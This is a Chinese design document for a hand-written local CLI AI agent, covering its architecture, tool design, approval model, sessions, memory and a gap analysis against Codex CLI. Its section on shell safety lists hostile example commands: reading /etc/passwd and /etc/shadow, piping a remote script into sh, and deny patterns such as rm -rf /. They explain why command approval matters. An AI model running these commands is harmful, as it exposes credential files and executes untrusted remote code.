# MyAgent · 目标与实现方式

> 一个不用任何 agent 框架、从空目录开始、逐文件手写的生产级 agent。
> 项目名 **MyAgent**，Python 包名 **agentlab**。
>
> 本文保留设计目标和历史决策。当前实现以[进度快照](progress.md)为准。2026-12-17 的[架构评审 v2](architecture-review.md)（全量重评）只立项核心问题（执行语义、逐请求预算、记忆生命周期、MCP 取消语义），边角项记"暂不处理清单"；A 和 B1–B4 均已完成，验收记录见进度 §5。

---

## 1. 目标

### 1.1 一句话

实现一个能在**本机真实干活**的命令行 agent：给它一句自然语言，它自己看文件、跑命令、查资料、改东西、验证结果，直到任务完成。

**编程只是其中一类任务，不是全部。** 这个定位决定了工具面和工作区模型，两者都不该按"代码仓库"来设计。

```
$ agentlab "把 agentlab/ 里所有 print 换成 logging，然后跑测试"
  ↳ read_file   agentlab/client.py
  ↳ edit_file   agentlab/client.py
  ↳ shell       pytest -q
  ↳ 读失败输出 → 再改 → 通过

$ agentlab "把 ~/Downloads 里这个月的发票合并成一个 PDF，按月份命名，再把金额汇总进 expenses.csv"
  ↳ list_files  ~/Downloads
  ↳ shell       pdftotext 发票_001.pdf -
  ↳ shell       qpdf --empty --pages *.pdf -- 发票_2026-11.pdf
  ↳ write_file  expenses.csv
  ↳ 发现 3 张金额对不上 → 报告给用户，不猜
```

同一个循环、同一套工具协议，区别只在工具集：前者要 `read_file`/`edit_file`，后者要 `shell` 和 PDF 命令行工具。

### 1.2 真正的目标不是"最强的 agent"

现成的 agent 框架很多。这个项目的价值在于**每一行代码都看得懂、每一个决定都有理由、每一步都能验证**。

所以有两个硬约束：

1. **不依赖任何 agent 框架**（LangChain / LlamaIndex / LangGraph / AutoGen 一律不用）。
   只用标准库 + 少量基础设施库（HTTP 客户端、终端渲染、JSON Schema 校验）。
2. **不写"魔法"**。没有任何"框架帮你处理好了"的黑盒。prompt 拼装、工具调用解析、上下文压缩、权限校验、失败重试，全部自己写。

### 1.3 "生产级"的验收标准

| 维度 | 具体要求 |
|---|---|
| 可观测 | 流式输出、每步耗时、token 账本（终端一行 + `~/.agentlab/run_usage.jsonl` 一行，后者可汇总） |
| 可恢复 | 会话落盘，进程重启能续跑 |
| 安全 | 文件工具收敛在工作区内；shell 与写操作需审批，见 4.10 |
| 健壮 | 网络错误分类重试；工具失败不弄死主循环；超时保护 |
| 可测 | 不联网也能跑完整循环（假模型客户端） |
| 可扩展 | 加一个工具 = 加一个类；换模型厂商 = 加一个适配器 |

### 1.4 形态：本地进程，不是服务

| | 是 | 不是 |
|---|---|---|
| 部署 | 一台机器上的一个进程 | 多用户服务端 / 容器编排 |
| 会话 | 一个进程一个 REPL；会话归 `storage/session.py` 所有，`Agent` 每次 run 重建（4.14） | 一个 HTTP 进程多路复用 N 个会话 |
| 界面 | 终端 REPL，边跑边说，危险动作当场问 | Web UI、SSE 接口、API 产品 |
| 状态 | 本机 `~/.agentlab/sessions/*.jsonl`，可 `--resume` | 云端存储、账号体系、多租户隔离 |

**为什么这条要写死**：安全模型完全建立在"用户就在键盘前"这个前提上——要跑的命令可以给他看，他看一眼就知道该不该放行。
服务端没有这个前提：请求来了没人能确认，只能靠事前写死的规则，而规则必然有洞（这是 3.14 撤掉黑名单的根因）。
所以形态不是口味问题，它决定了安全模型能长成什么样。

> 2026-11-27：`main.py`（FastAPI）、`frontend/`、`serve.sh` 已全部删除。
> 它们唯一不可替代的作用是"无 TTY 的 e2e 对照"，而这个对照用 20 行脚本直调 `Agent.run()` 就能做到，不需要 HTTP 层。
> 代价是仓库一度没有入口；`cli/` 已落地（2026-11-27，见 progress 3.15），现在 `agentlab` 命令直接可用。

---

## 2. 总体架构

终端调用装配层，装配层创建运行所需的对象。下图按职责分组，基础契约可单独导入。

```
┌──────────────────────────────────────────────────────────┐
│cli/          REPL、流式渲染、审批交互（main.py 入口）     │ L7
├──────────────────────────────────────────────────────────┤
│assembly/     装配：拼 system prompt、造 client、建 Agent  │ L7
│              注册工具；背景资源（AGENTS.md/skills/memory） │
├──────────────────────────────────────────────────────────┤
│core/agent.py  主循环：调模型 → 执行工具 → 回填 → 再循环   │ L3
├──────────────────────────────────────────────────────────┤
│core/context.py  历史管理、token 预算、压缩               │ L4
│storage/      会话、运行用量、跨会话记忆                   │ L6
│              输出存档(output_archive)                    │
├──────────────────────────────────────────────────────────┤
│llm/          模型适配器（OpenAI 兼容）                   │ L1
│tools/        注册表、内置工具与 MCP 适配                  │ L2
├──────────────────────────────────────────────────────────┤
│core/types.py + core/textutil.py + core/events.py         │ L0
│              数据契约 + 文本工具 + 事件流（零依赖）      │
└──────────────────────────────────────────────────────────┘
```

`core/types.py` 仅依赖标准库。包入口延迟加载主循环与 OpenAI 兼容适配器，单独导入 `Message` 或 `LLMClient` 时无需加载 HTTP 客户端和工具注册表。

---

## 3. 文件路线图

| 层 | 文件 | 职责 |
|---|---|---|
| L0 | `core/types.py` | 数据契约：Message / 三种内容块 / ToolDefinition / Usage / Completion / AgentResult / `get_message_group_size` |
| L0 | `core/textutil.py` | 文本工具：`strip_unencodable`（编码安全）+ `flatten_and_clip`（压平截断） |
| L0 | `core/events.py` | 事件流 ✅：`step_start` / `assistant_reply` / `tool_call` / `tool_result`，把"过程"和"结果"分开，UI 与内核解耦 |
| L1 | `llm/base.py` | 客户端抽象、错误分类 |
| L1 | `llm/openai_compat.py` | OpenAI 兼容协议适配器（DeepSeek / OpenAI / Kimi / vLLM） |
| L2 | `tools/base.py` | 工具协议、执行结果、输出截断 |
| L2 | `tools/registry.py` | 注册表与六道守门：查表 / 解析 / 校验 / 超时 / 兜异常 / 截断（不做权限判断） |
| L2 | `tools/workspace.py` | 工作区根目录与路径越界检查 |
| L2 | `tools/builtin/fs.py` | read_file / write_file / edit_file / list_files / grep（工作区越界检查，不含权限判断） |
| L2 | `tools/builtin/fetch.py` | GET 一个 http/https 地址，回状态码与正文；无本机副作用，因此不审批 |
| L2 | `tools/builtin/shell.py` | 任意命令执行 + 审批 + 危险模式拒绝 |
| L2 | `tools/builtin/memory.py` | 将 `save_memory` 暴露给模型，调用存储层保存全文 |
| L2 | `tools/mcp/` | 配置、协议和传输，`manager.py` 管理连接并将远端工具适配为本地 Tool |
| L3 | `core/agent.py` | 主循环与全部停止条件、并行工具执行 |
| L4 | `core/context.py` | 历史管理、token 预算、上下文压缩 |
| L6 | `storage/session.py` | JSONL 会话存储 ✅、断点续跑 |
| L6 | `storage/run_usage.py` | 运行用量（每次 Agent 运行一行，可汇总）✅ |
| L6 | `storage/output_archive.py` | 输出存档（内容寻址，供模型读回）✅ |
| L6 | `storage/memory_store.py` | 管理记忆文件的路径、读取、校验和覆盖保存 |
| L7 | `cli/` | `arguments.py` 解析参数，`main.py` 分发命令，`repl.py` 和 `render.py` 负责交互与展示 |
| L7 | `assembly/prompt.py` | 对话开始前加载基础提示词，每轮任务追加最新记忆 |
| L7 | `assembly/` | 装配层：读背景资源（AGENTS.md / skills / memory）拼 system prompt、造 client、建 Agent、注册工具（2026-12-11 从 `cli/` 分出） |
| 验证 | 临时脚本与 CLI | 依照[协作约定 §4](working-agreement.md)现场验证 |

---

## 4. 关键设计决策

每一条都是"不这么写就会出事故"，不是风格偏好。

### 4.1 数据契约先行

先定 `Message` / `ContentBlock` / `Completion` 的形状，再写逻辑。原因：agent 的 bug 八成出在数据结构上——工具结果和调用对不上号、历史里塞了半截 JSON、重试时把已发出的消息改脏。

### 4.2 内部消息模型直接对齐 OpenAI

> 2026-11-18 修订：原方案是"厂商中立"（选 Anthropic 形态、把 OpenAI 差异推到适配器）。
> 后来判定：实际要接的是 DeepSeek / Kimi / vLLM 这类 **OpenAI 兼容服务**，
> 内部的"中立形态"等于凭空多一层翻译，每种翻译都是一类 bug 的来源。
> 于是改为内部直接说 OpenAI 的话，代价是以后接 Anthropic 要写反向适配器。

内部只认三种内容块：`TextBlock`、`ToolCallBlock`、`ToolResultBlock`，且形态就是 OpenAI 的：

- 角色 `system` / `user` / `assistant` / `tool`
- 工具调用是 `tool_calls`，参数 `arguments` 保留 JSON 字符串原文
- 一条工具结果 = 一条 `role="tool"` 消息（批量构造由 `core/agent.py` 中的 `_tool_results_to_messages` 处理）
- `Usage.cached_input_tokens` 对应 `prompt_tokens_details.cached_tokens`

`StopReason` 仍用语义名（`end_turn` / `tool_use` / `max_tokens` / `refusal`），
但映射表写死在 `types.py` 的文档字符串里：`stop` / `tool_calls` / `length` / `content_filter`。

### 4.3 过程（Event）与结果（Message）分离

`Message` 是要发给模型的东西，必须持久化、可回放。`Event` 是过程广播（"正在生成"、"工具开始跑"），可以丢。

混用是最常见的架构错误：一旦把 UI 关心的状态塞进 prompt，模型会被无关噪音干扰，token 也白烧。

### 4.4 工具失败是"数据"，不是"异常"

工具是模型的外设。外设坏了，正确做法是把故障翻译成模型能读懂的一句话：

```
文件不存在: src/a.py（可用 list_files 查看目录）
参数校验失败: text 应为 string，收到 integer
执行超时（>30s），可以缩小范围重试
```

模型读到这些会自己换条路。**抛异常穿透主循环，等于剥夺了模型自我修复的机会。**

### 4.5 参数校验统一在注册表做

每个工具自己写 `if "path" not in args` 一定会漏。统一用 JSON Schema 校验，错误信息精确到字段，工具作者不用重复劳动。

### 4.6 重试策略：已经吐过字就不重试

流式响应中途失败时，若已经向用户输出了文字，重试会让内容出现两遍；更糟的是，若前半截已触发工具调用，重试等于**把副作用执行两遍**。

因此重试只发生在"还没吐出任何内容"时。

### 4.7 并行工具执行但结果顺序保真

同批调用按原顺序调度。连续的 `read_file`、`list_files`、`grep` 最多 4 个并行。遇到写入或其他未明确允许并行的工具，先等前面的读取结束，再单独执行该调用。后续读取等它完成后再开始。整批结果仍按原顺序和调用 ID 回填。

### 4.8 工具结果必须一次性整批回填

OpenAI 要求每个 `tool_call` 都有对应的 `tool` 响应，缺一个就 400。所以一批工具执行完后，每个调用生成一条对应的 tool 消息，整批按原顺序追加到历史。

### 4.9 上下文必须有预算和压缩

长任务会撞上下文上限。这不是靠重试能解决的，必须由 `context.py` 主动压缩（保留最近 N 轮 + 关键工具结果摘要）。

### 4.10 边界：fs 工具收敛到工作区，shell 只能靠审批

> 2026-11-27 修订：原表述是"路径收敛是安全底线"。加入 shell 与"通用 work agent"定位后，这句话只能覆盖一半。
>
> 2026-11-28 落地：`shell.py` 按此分层实现——工具内 `await approve(...)`，CLI 负责打印完整命令并读 y/N；6 条危险模式直接拒。

**对文件工具，路径收敛仍然是硬约束**：`../../etc/passwd`、指向外部的软链接，一律先 `resolve()` 再校验是否在授权根内。

**但它不能推广成整个 agent 的安全模型。** 有了 shell，路径校验就形同虚设：

```
cat /etc/passwd
python -c "open('/etc/shadow').read()"
curl -s https://x.sh | sh
```

这不是实现漏洞，而是 shell 的定义——它的能力就是执行任意命令。任何"在命令字符串里拦危险路径"的尝试（正则、关键字黑名单、路径白名单）都会漏，因为 shell 是图灵完备的。

于是分层很清楚：

| 手段 | 用在哪 | 为什么可行 |
|---|---|---|
| 路径收敛 | fs 工具 | 工具的参数语义固定，`resolve()` 后就是真实路径 |
| 命令级审批 | shell | 人看得见完整命令 + 工作目录，能判断；不需要穷举规则 |
| 默认拒绝的危险模式 | shell | `rm -rf /`、`sudo`、`curl \| sh` 这类"问都不必问"的直接挡 |

换来的结论：**安全感来自"有人看着"，不是"规则够多"**。这也是 3.14 撤掉路径黑名单的同一个判断。

### 4.11 命名：声明用 Definition，内部转换用 `_源_to_目标`

> 2026-11-19 定案，2026-12-01 按 review 改成 `源_to_目标`（第二次改名）。

- 给模型看的工具说明书叫 `ToolDefinition`，不叫 `ToolSpec`——它是**声明**，不能执行；
  将来可执行的工具叫 `Tool`（`tools/base.py`）。定义与实现成对命名。
- 内部转换函数写清来源和目标，如 `_messages_to_openai` / `_tools_to_openai` /
  `_openai_to_completion`，`storage/session.py` 里是 `_message_to_record` / `_record_to_message`，
  `storage/run_usage.py` 里是 `_record_to_json_line` / `_json_line_to_record`。跨协议的那一端用**协议名**
  并且只出现一次；目标若是磁盘上的一行，就叫 `json_line` / `record`。不用 `encode`/`decode`
  （只说"变个形状"，没说变成什么），也不用 `to_openai_xxx`（源没进名字，反方向就配不齐）。
- **不要重复源名**：`messages_to_request_messages` 里 "messages" 说了两遍（2026-12-01 第二次
  review 被点名），`usage_to_usage` 同理。名字里每个词只该出现一次，方向由 `_to_` 前后决定。
- **不引入只在文档里解释一次的私有术语当名字**：原先的目标名是 `wire`（"线上的格式"），
  2026-12-01 被使用者点名删掉——"我根本看不出来"。名字要能自己说明形状，代价是长几个词。
- 转换函数放在**模块级、私有**（`_源_to_目标`），不写成 `Xxx.from_源` 这类夹具式构造：
  方向该出现在名字里，而不是让读者记住哪个 `from_` 是从什么变成什么。`AgentRunRecord.from_result`
  已按此删掉。
- 模型一次调用的完整结果叫 `Completion`，**刻意不改**：它贴着 OpenAI 协议
  （`/chat/completions`、`completion_tokens`），换成 `ModelResponse` 反而丢掉这层对齐。
  与 4.2 同源的原则：**协议形态贴近协议，语义判断用自己的词**（如 `StopReason`）。

### 4.12 工具结果：字符串 + 两个本地标记，超长砍中间

`ToolResult` 只有三个字段：`content`（给模型看的文本）、`is_error`（本地语义，协议里没有）、
`truncated`（本地可观测性）。刻意不做成"任意对象 + 事后序列化"：

- 模型只能读文本，结构化值进 prompt 前总得序列化一次，不如在工具里做完；
- 工具作者因此被迫想清楚"这个输出打印出来，模型能看懂吗"。

截断超过 24k 字符时砍**中间**：报错结论在末尾，`import` 与定义在开头，砍中间丢的信息最少。
切口**对齐行边界**——半行会让模型以为结构到此为止（`def foo(x):` 后面跟 `    ret`），
据此去改文件必然匹配失败。`head_ratio` 可按工具调（`bash` 偏尾部、`grep` 偏头部）。

但这只是**兜底**。真正的解法是工具自带分页（`read_file` 的 offset/limit），长输出一开始
就不该整段塞进上下文。

**被砍掉的部分不扔**（3.24）：超过 2000 字符的结果，原文先写一份副本到
`<工作区>/.agentlab/output_archive/<工具名>-<内容哈希>.txt`，并在结果最前面标一行
`[本次输出 N 字符，全文另存 …（需要时用 read_file 读取）]`。路径必须放最前，因为
`context.compact_messages()` 压缩时只留开头 300 字符——放尾巴上，模型就再也找不到那份副本。
副本放工作区内而不是 `~/.agentlab/`：`read_file` 的沙箱本来就能读到，不必给沙箱开白名单；
文件名是内容哈希，同一份输出第二次落盘先核对内容，一致时复用并刷新保留期。

### 4.13 验收靠"跑起来"：主入口 + 客户端，不靠断言

> 2026-11-20 定案：根目录 `main.py`（FastAPI + uvicorn）作服务入口，仓库不保留测试目录。
> 此前写过一版 4 个真实网络集成测试，验证 M1 通过后按决定删除。
>
> 2026-11-27 修订：目标形态改为本地 CLI，验收对象从"HTTP 请求"换成"终端里的一条任务"：
> `agentlab "把 ~/Downloads 里的 PDF 合并"`，看它跑、看它问、看它报告。Web 壳已删除，见 1.4。

- **每落地一个能力就跑一条真实任务**：看完整往返——模型输出、token 账、延迟、
  工具到底有没有被调用。这一阶段要回答的是"它能不能用"，断言回答不了。
- **入口一个个长出来**，不一次铺满：CLI 先只支持"一句话进、全文出"，再加上流式、
  再上审批。每加一个都当场跑通再进下一个。
- **能力一个个长出来**，同理：`/chat`（单轮）→ 工具循环 → 会话续聊 → 压缩 → CLI，
  每一步都留一条真实输出在 `progress.md` 里。
- **代价**：没有回归保护，改坏了靠人发现。这个代价被明确接受，M6 再补自动化测试。

### 4.14 三种寿命：进程 / 会话 / run

状态按"活多久"分成三层，跨层的状态流动只允许向下传递（进程 → 会话 → run），不允许反向驻留。

| 层 | 寿命 | 里面有什么 | **绝不能有什么** |
|---|---|---|---|
| 客户端进程 / daemon | 应用开着就活着 | UI、会话列表、进程管理 | agent 状态、历史内容 |
| 会话（session） | 跨进程，落盘后永久 | messages、工具调用与结果、todo、文件快照、权限记录 | 循环状态、流式缓冲 |
| agent 实例 / run | 一次用户输入 → 一次 run | prompt 组装、循环状态、流式缓冲 | 任何跨任务复用的东西 |

判定一句话：**问"进程重启后它该不该还在"**——该在的进会话层，不该在的留在 run 层。

由此五条硬约束：

- **R1 存储只存原始，压缩是发送时的视图。** `context.py` 的裁剪发生在每次 run 入口，压掉的消息不能写回历史。会话层存的是"用户和模型确实交换过什么"，不是"这轮模型看到了什么"。
- **R2 历史的唯一所有者是会话层。** UI（`cli/`）可以持有 `session_id` 和视图缓存，但不持有消息列表本身。
- **R3 run 不跨任务持有状态。** 客户端、连接池、注册表、`Agent` 实例一律每 run 重建，跑完关掉——已按此实现（`assembly.assemble.run_agent`），原因见 `assembly/assemble.py` 里 `AsyncClient` 绑定 event loop 的注释。
- **R4 会话记录按"事件"存，不按"消息列表"存。** 落盘时用 JSONL，每行带 `type`（先是 `message`，之后 `approval` / `snapshot`），加新类型不需要迁移老文件。
- **R5 层与进程不绑定。** 现在的单进程 CLI 里三层都活在同一个 OS 进程里，但代码边界照旧；将来要拆 daemon 时，变的是部署形态，不是这三个定义。

**会话 ID 全局唯一（2026-12-16）**　同一个 `SessionStore.directory` 下，活动区 `{id}.jsonl` 与归档区 `archived/{id}.jsonl` 共用一套 ID。切换工作区不会改变它。使用不同的 `AGENTLAB_SESSIONS` 目录可以隔离历史。

| ID 当前状态 | `--session ID` | `--resume ID` | `--fork ID` | 管理操作 |
|---|---|---|---|---|
| 两区均无记录 | 新建，首次保存时落盘 | 拒绝 | 拒绝 | 找不到会话 |
| 仅活动区存在 | 续聊 | 续聊 | 复制到新 ID | 可归档或删除 |
| 仅归档区存在 | 提示先恢复 | 提示先恢复 | 提示先恢复 | 可恢复或删除 |
| 旧版两区同名 | 拒绝 | 拒绝 | 只复制活动历史 | 拒绝归档、恢复和删除，保留两份 |

`SessionStore` 统一判断 ID 归属。自动选名和分叉目标避开两区已用的 ID。归档、恢复只移动文件，删除释放 ID，不清除历史用量。CLI 不自行判断文件是否存在。显式 `--fork ID` 可救出旧版冲突中的活动历史，未指定 ID 时不会自动挑选冲突中的一份。

同一 Linux 主机的写操作使用短时目录锁，在锁内复查 ID 和文件版本，模型请求期间不持锁。空会话不写文件，也不预留 ID。两个终端同时选中空闲 ID 时，只有首次成功保存的一方创建历史，另一方收到冲突提示。已打开的历史若被替换、追加或删除，旧句柄不能继续追加。版本由文件元数据生成，JSONL 格式不变。

**已改（2026-11-27）**：原来 `cli` 用 `history[:] = result.messages` 把压缩结果写回历史（违反 R1），现在改成"切出最后一条 `user` 之后的部分，`Session.append_messages()` 只追加原始消息"——按长度切不行，`Agent.run` 入场会把前缀压短。同时删掉了 `Session` 上的 `asyncio.Lock`：它从未被任何代码 acquire（`_drop_one_session` 里的 `locked()` 判断因此恒假），而 `asyncio.Lock` 在首次使用时绑定当时的事件循环，CLI 每个任务一次 `asyncio.run()`，跨循环复用会抛 `RuntimeError`。

### 4.15 存储坐标两化：跟人 / 跟项目（2026-12-10 定案）

落盘位置只有两个坐标，判据一句话：**这份数据描述"谁"**——描述人的进 `~/.agentlab/`，描述项目的进 `<工作区>/`。"启动目录"（cwd）不参与任何落盘决策。

| 数据 | 坐标 | 说明 |
|---|---|---|
| sessions、run_usage | `~/.agentlab/` | 跟人走：换工作区不丢对话与用量（现状已正确） |
| `.env` | `<root>/.env` 优先 + `~/.agentlab/.env` 兜底 | 跟人为主，项目可覆盖（模型/base_url）；load_dotenv 不覆盖已有变量，先读项目级即优先 |
| AGENTS.md | `~/.agentlab/AGENTS.md` → `<root>/AGENTS.md` → `<root>/AGENTS.override.md` | 三级合并，顺序即优先级（后文压前文），项目比全局具体 |
| skills | `~/.agentlab/skills/` + `<root>/.agentlab/skills/` | 两级合并，同名项目覆盖；**机制不对称是刻意的**：项目级正文按需 read_file（沙箱读得到），全局级正文发现时直接注入 system prompt——home 在 read_file 沙箱之外读不到，所以全局技能应当少而精 |
| mcp.toml | `~/.agentlab/mcp.toml` + `<root>/.agentlab/mcp.toml` | 两级合并，同名 server 项目覆盖 |
| memories | `~/.agentlab/memories/MEMORY.md` | 跟人走：agent 自己积累的偏好/教训，跨项目生效（4.16） |
| output_archive | `<root>/.agentlab/output_archive/` | 工作区内是硬约束（4.12：放 home 就得给 read_file 沙箱开白名单）；中间产物的价值窗口是"最近几天"，每次 run 开头仅清理超过 7 天、文件名和内容哈希一致的普通副本 |

两级合并而非严格降级的理由：全局层描述的是"这个人怎么干活"（人级偏好与常用服务），项目里有自己的配置不该把全局层静默吞掉——所以是"全局打底、项目覆盖"，不是"有项目就用项目"。

### 4.16 跨会话记忆（memory，2026-12-10 定案）

agent 每轮对话都从零开始，用户的持久偏好与踩过的坑每次都要重讲。memory 解决这个：agent 自己积累、跨会话生效。对齐 codex 的 memory 语义，但**只做轻量版**——codex 的完整版是"会话空闲 12h 后后台提炼合并"的两阶段流水线，依赖常驻进程；agentlab 每 run 一次短命进程，没有后台，所以砍掉流水线，只留"模型主动写 + 启动注入"。

| 面 | 设计 |
|---|---|
| 存储 | 单文件 `~/.agentlab/memories/MEMORY.md`（跟人走，跨项目生效）；明文 markdown，人能直接打开看 |
| 读 | 每次 run 装配时读入，作为 system prompt 第四段注入（通用规则 → AGENTS.md → skills → memory）；**文件为空也注入机制说明**——模型得知道有 save_memory 工具才会用 |
| 写 | 唯一工具 `save_memory(content)`：**覆盖式**——content 是"更新后的完整记忆"，模型把新条目与现有记忆合并后整体给出（现有记忆就在它的上下文里，合并交给模型自己，工具不做智能合并） |
| 大小上限 | `storage/memory_store.py` 限制每次写入最多 8,000 字符。读取时保留完整正文，避免覆盖保存时丢失尾部 |
| 分工 | 与 AGENTS.md 互补：AGENTS.md 是**人写**的规矩（权威、项目可覆盖），memory 是 **agent 自己**积累的偏好与教训（全局、可能出错）；人的规矩压 agent 的记忆——AGENTS.md 排在 memory 之前 |

刻意不做：read 工具（注入已在上下文，home 在 read_file 沙箱外也不需要）、条目分类/标签、后台自动合并、sqlite 中间库。以后想升级完整版，自动合并可以做成"run 结束时顺手合并一次"来补。

---

## 5. 开发方式

**一次只加一个文件，一个文件只解决一个问题。**

每个文件的固定流程：

1. 讲清楚它解决什么问题、不解决什么问题
2. 写代码（尽量短，注释写"为什么"而不是"是什么"）
3. **现场跑一遍**，贴真实输出
4. 讲调用关系：谁调它，它调谁
5. 通过后才进入下一个文件

已经能跑的代码绝不推倒重来；发现设计错误时，宁可多花一轮重构，也不在上面继续叠加。

---

## 6. 技术选型

| 选择 | 理由 |
|---|---|
| Python 3.11+ | 类型注解、`match`、`asyncio` 生态成熟；代码短，适合讲原理 |
| `httpx` | 异步 + 流式（SSE）支持好；不用官方 SDK 是为了看清协议本身 |
| `jsonschema` | 工具参数校验的事实标准 |
| `rich` | 终端流式渲染、Markdown、语法高亮 |
| `python-dotenv` | 本地读 `.env` |
| `pytest` + `pytest-asyncio` | 测试 |
| `uv` | 依赖安装与虚拟环境（比 pip 快一个数量级） |

运行环境：WSL2 Ubuntu 24.04 + Python 3.14 + venv。

---

## 7. 里程碑

| 阶段 | 内容 | 产出 |
|---|---|---|
| **M1 地基** | 数据契约、模型客户端 | 能对着模型说一句话并打印回答 |
| **M2 工具** | 工具协议、注册表、文件工具 | 能读文件、改文件 |
| **M3 循环** | 主循环 | 能多步完成任务 |
| **M4 客户端** | `cli.py`（REPL、每 run 重建 agent、会话归 session 层）✅ + `events.py`（边跑边说）✅ | 终端里能真实跑一条任务，过程可见 |
| **M5 泛化** | `shell`（审批 + 危险模式拒绝）✅、`fetch`（只读网络）✅ | `shell`（3.16）、`fetch`（3.17）已落地；多根授权工作区（`--allow`）实现后判定收益不抵概念成本，已回滚 |
| **M6 质量** | 会话落盘与 `--resume` ✅、运行用量落盘（`storage/run_usage.py`）✅、上下文压缩改进（大输出落盘）；自动化测试不做，回归由使用者手测 | 可长期使用 |

---

## 8. 目标形态与差距（对标 Codex CLI）

> 2026-12-03 重写。对标对象从 CodeBuddy CLI 换成 **OpenAI Codex CLI**（`openai/codex`，Rust + TypeScript，本地参考仓库位于项目内的 `reference/codex/`）。
> 理由：Codex 是 OpenAI 的官方本地 agent，功能面更完整、更成体系，且开源可读。
> 注意：对标的是**功能面与交互形态**，不是实现——Codex 是约 178 个 Rust crate 的巨兽，agentlab 是手写 Python、追求「每一行看得懂」，所以只取其「该有什么能力」，用自己的精简方式落地。
> 关键事实：codex 仓库的 `docs/*.md` 大多是外链占位页，真实功能面在 `codex-rs/`（Rust）源码里；本节的清单来自对源码的梳理（证据见 `reference/codex/` 内各文件）。

### 8.1 Codex 的功能面全景（最终形态的完整版图）

按域分组：

1. **会话形态**：交互 TUI + `exec`（非交互执行）+ `review`（非交互 code review）+ 会话管理（`resume` / `fork` / `archive` / `unarchive` / `delete` / `queue`）+ 桌面 app + SDK（Python / TypeScript 库化）。
2. **上下文**：AGENTS.md（项目分层指令，root→cwd 逐层叠加，`AGENTS.override.md` 本地覆盖）+ skills（可复用技能）+ developer / system instructions + memories。
3. **安全**：sandbox（OS 级隔离：macOS Seatbelt / Linux bwrap+seccomp+landlock / Windows token）+ execpolicy（Starlark 前缀规则，决策 `allow` / `prompt` / `prompt-user` / `forbidden`）+ approval_policy（`untrusted` / `on-request` / `never`）+ PermissionProfile。
4. **可扩展**：MCP（stdio / HTTP + OAuth）+ plugins（marketplace）+ 自定义模型 provider（Ollama / LM Studio / Bedrock / GCP）+ slash commands（约 60 个交互命令 + presets）+ 生命周期 hooks。
5. **配置**：TOML 分层合并 + JSON Schema 校验（用户 `~/.codex/config.toml` + profile + 企业托管层）。
6. **多 agent**：子 agent spawn（`spawn_agent` / `send_message` / `wait_agent` / `interrupt_agent`）+ message board + parent/child 拓扑。
7. **认证**：OAuth 浏览器登录 / device-code / API key / access token，凭据可存 OS keyring。

### 8.2 agentlab 现状对照

| Codex 能力 | agentlab 现状 |
|---|---|
| 交互 TUI | ✅ REPL |
| 非交互 exec | ✅ 一次性模式（无 JSONL / 结构化输出） |
| 流式输出 | ✅ M7 逐 token |
| 会话 resume | ✅ `--resume` / `--session` |
| 会话 fork / archive / delete / queue | 已支持分叉、归档、恢复归档和删除。队列暂缓 |
| 工具 | ✅ 8 个内置工具，另可注册外部 MCP 工具 |
| 用量 / 账单 | ✅ `run_usage` |
| 大输出存档 | ✅ `output_archive` |
| AGENTS.md 项目指令 | ✅ M8 已落地（AGENTS.md + AGENTS.override.md） |
| skills | ✅ 用户级与项目级技能，同名项目覆盖 |
| 跨会话记忆 | ✅ 每轮任务读取，工具覆盖保存，同一 REPL 下一轮生效 |
| sandbox（OS 级） | ✅ M9 已落地（bwrap 三档）；网络 opt-in 未做（见 8.5） |
| execpolicy（命令规则） | ✅ M8 已落地（command_policy：allow/prompt/forbidden + 自检 + --check-policy） |
| approval_policy 多档 | ❌ 只有 y/N |
| MCP | ✅ stdio / HTTP 工具发现与调用，排队中已取消的请求跳过发送 |
| plugins / hooks | ❌ |
| 模型 provider 扩展 | ⚠️ OpenAI 兼容单一 base_url |
| 多 agent / 子 agent | ❌ |
| 认证 | ⚠️ 只有 `.env` API key |
| 配置体系 | ⚠️ 已有两级 `.env`、MCP 配置和用户命令策略，尚无统一配置层 |
| 程序化接口（SDK / JSONL） | ❌ |

### 8.3 差距分档（历史规划，当前状态见 8.2 与 8.4）

**第一档 —— codex 最标志性的「本地 agent」能力，先做：**

| 缺口 | 说明 |
|---|---|
| AGENTS.md | 项目分层指令，从 root→cwd 收集拼接注入上下文。实现便宜（读文件拼进 system prompt），价值极高 |
| execpolicy | 命令审批规则（allow / prompt / forbidden），替换「shell 全 y/N + 6 条 deny」。agentlab 可先做简单前缀规则，不必上 Starlark |

**第二档 —— 安全硬隔离：**

| 缺口 | 说明 |
|---|---|
| sandbox | OS 级隔离（Linux seccomp / landlock）。最难但最值钱，是 codex「放心让它跑命令」的底气 |

**第三档 —— 可扩展 + 可编程：**

| 缺口 | 说明 |
|---|---|
| skills | 可复用技能（SKILL.md），把领域知识从系统提示里解耦、按需加载 |
| MCP | 外部工具 server 协议（stdio / HTTP） |
| 程序化接口 | `exec --json` / JSONL / SDK，对标 codex 的 exec + sdk/ |

**第四档 —— 会话 + 生态：**

| 缺口 | 说明 |
|---|---|
| 会话管理 | fork / archive / delete / queue |
| slash commands 扩充 | 目前只有 :q / :reset / :sessions / :help（2026-12-14 定调：不做扩充，缺哪个加哪个） |
| 多 agent / 子 agent | spawn_agent + message board |
| plugins / hooks / config 体系 | 生态化 |

**明确不做（保持 1.4「本地 CLI」定位）：**

- 桌面 app（`codex app`）、app-server、云端托管 —— 是 codex 的可选延伸，不是核心；agentlab 保持「本地 CLI 单进程」。
- 多模态、产品化运维（doctor / update / daemon）—— 同前，等真到那一步再说。
- **程序化接口（`exec --json` / JSONL / SDK）**—— 2026-12-10 定调搁置：agentlab 定位「人用 CLI」，脚本化形态等有真实使用方再说。

### 8.4 后续里程碑（M7 起）

| 阶段 | 内容 | 产出 |
|---|---|---|
| **M7 流式输出 ✅** | 逐 token 打字机 | 已落地 |
| **M8 上下文与审批 ✅** | AGENTS.md + command_policy（对齐 codex：allow/prompt/forbidden + 自检 + --check-policy） | 已落地 |
| **M9 sandbox ✅** | bwrap 三档（read-only / workspace-write / danger-full-access） | 已落地；联网 opt-in 未做（见 8.5） |
| **M10 可扩展（skills / MCP）✅** | skills（.agentlab/skills + 三级披露）+ MCP（mcp.toml / mcp__ 前缀 / required/optional） | 工具与知识可扩展 |
| **M11 跨会话记忆 ✅** | 读：启动时注入 `~/.agentlab/memories/MEMORY.md`；写：`save_memory` 工具落盘 | 跨 run 记得住事 |
| **M12 会话管理 ✅** | delete / archive / fork / `-l` 标题 / `--resume <ID>` 已落地；slash commands（2026-12-14 定调不做）、多 agent、插件留待 | 会话管理部分完成 |

### 8.5 已实现功能的已知缺陷（后续统一迭代）

| 项目 | 当前实现 | 进度与后续方向 |
|---|---|---|
